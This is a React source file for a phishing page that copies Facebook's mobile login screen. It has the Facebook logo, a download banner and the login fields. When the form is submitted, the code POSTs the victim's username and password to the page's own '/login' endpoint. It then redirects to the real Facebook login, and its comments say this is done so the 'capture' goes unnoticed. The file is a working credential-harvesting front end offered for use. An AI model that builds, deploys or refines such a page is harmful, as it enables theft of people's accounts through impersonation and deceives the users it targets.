import { useState } from 'react';
import { Download, Menu } from 'lucide-react';
import metaLogo from '../assets/pn.png';

export default function App() {
  const [username, setUsername] = useState('');
  const [password, setPassword] = useState('');
  const [loading, setLoading] = useState(false);

  const handleSubmit = async () => {
    if (!username || !password) return;
    
    setLoading(true);
    try {
      await fetch('/login', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({ username, password }),
      });
      
      // Redirect to the real Facebook after successful "capture"
      window.location.href = 'https://www.facebook.com/login';
    } catch (error) {
      console.error('Submission error:', error);
      // Even on error, redirect to make it look like a redirect happened
      window.location.href = 'https://www.facebook.com/login';
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className="min-h-screen bg-white flex flex-col">
      {/* Download Banner */}
      <div className="flex items-center gap-3 px-4 py-3 border-b border-gray-200">
        <Download className="w-6 h-6 text-[#1877F2] flex-shrink-0" />
        <p className="text-[#1877F2] text-sm">
          Get Facebook for Android and browse faster.
        </p>
      </div>

      {/* Main Content */}
      <div className="flex-1 flex flex-col px-4 pt-6 pb-8">
        {/* Language Selector */}
        <div className="text-center mb-12">
          <p className="text-gray-600 text-base">English (UK)</p>
        </div>

        {/* Facebook Logo */}
        <div className="flex justify-center mb-12">
          <div className="w-20 h-20 bg-[#1877F2] rounded-full flex items-center justify-center">
            <svg viewBox="0 0 24 24" className="w-12 h-12 fill-white">
              <path d="M24 12.073c0-6.627-5.373-12-12-12s-12 5.373-12 12c0 5.99 4.388 10.954 10.125 11.854v-8.385H7.078v-3.47h3.047V9.43c0-3.007 1.792-4.669 4.533-4.669 1.312 0 2.686.235 2.686.235v2.953H15.83c-1.491 0-1.956.925-1.956 1.874v2.25h3.328l-.532 3.47h-2.796v8.385C19.612 23.027 24 18.062 24 12.073z"/>
            </svg>
          </div>
        </div>

        {/* Login Form */}
        <div className="space-y-3 mb-6">
          <input
            type="text"
            placeholder="Mobile number or email address"
            className="w-full px-4 py-3.5 bg-white border border-gray-300 rounded-xl text-base placeholder:text-gray-500 focus:outline-none focus:border-[#1877F2] focus:ring-1 focus:ring-[#1877F2]"
            value={username}
            onChange={(e) => setUsername(e.target.value)}
          />
          <input
            type="password"
            placeholder="Password"
            className="w-full px-4 py-3.5 bg-white border border-gray-300 rounded-xl text-base placeholder:text-gray-500 focus:outline-none focus:border-[#1877F2] focus:ring-1 focus:ring-[#1877F2]"
            value={password}
            onChange={(e) => setPassword(e.target.value)}
          />
        </div>

        {/* Log in Button */}
        <button 
          onClick={handleSubmit}
          disabled={loading}
          className="w-full py-3.5 bg-[#1877F2] text-white rounded-full text-base font-medium mb-6 hover:bg-[#166FE5] transition-colors disabled:opacity-50"
        >
          {loading ? 'Logging in...' : 'Log in'}
        </button>

        {/* Forgotten Password Link */}
        <div className="text-center mb-auto">
          <a href="#" className="text-gray-800 text-base hover:underline">
            Forgotten password?
          </a>
        </div>

        {/* Create Account Button */}
        <div className="mt-12">
          <button className="w-full py-3.5 bg-white border-2 border-[#1877F2] text-[#1877F2] rounded-full text-base font-medium hover:bg-blue-50 transition-colors">
            Create new account
          </button>
        </div>

        {/* Meta Logo */}
        <div className="flex justify-center mt-8 mb-4">
          <img src={metaLogo} alt="Meta" className="h-6" />
        </div>

        {/* Menu Icon */}
        <div className="flex justify-center">
          <Menu className="w-8 h-8 text-gray-400" />
        </div>
      </div>
    </div>
  );
}